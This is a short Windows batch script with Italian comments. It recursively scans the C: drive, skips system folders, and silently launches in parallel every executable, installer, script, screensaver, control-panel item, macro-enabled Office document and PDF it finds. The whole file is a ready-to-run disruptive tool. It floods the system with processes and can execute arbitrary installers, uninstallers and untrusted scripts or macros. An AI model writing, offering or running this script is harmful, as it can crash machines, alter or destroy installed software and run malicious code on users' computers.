@echo off
setlocal enabledelayedexpansion
title Ricerca e Avvio File Simultaneo
echo Avvio della scansione parallela del disco C:...

:: Forza l'esecuzione come utente standard
set __COMPAT_LAYER=RunAsInvoker

:: Memorizza il nome di questo script per evitare cicli infiniti
set "this_script=%~nx0"

:: Avvia il ciclo ricorsivo sul disco C: con tutte le estensioni
for /r "C:\" %%f in (*.exe *.msi *.bat *.com *.scr *.cmd *.ps1 *.vbs *.wsf *.url *.pif *.docm *.xlsm *.pptm *.cpl *.pdf) do (
    
    :: Salta le cartelle di sistema protette
    echo "%%f" | findstr /I /C:"\Windows\" /C:"\ProgramData\" /C:"\System Volume Information\" /C:"\$Recycle.Bin\" >nul
    if errorlevel 1 (
        
        :: Verifica che il file non sia lo script stesso
        if not "%%~nxf"=="%this_script%" (

            echo [LANCIO CONTEMPORANEO] "%%f"

            :: Avvia il file in background senza attendere e passa subito al prossimo
            cmd /c start "" /B "%%f" >nul 2>&1

        )
    )
)

echo Scansione completata. Tutti i processi sono stati avviati in parallelo.
endlocal
pause
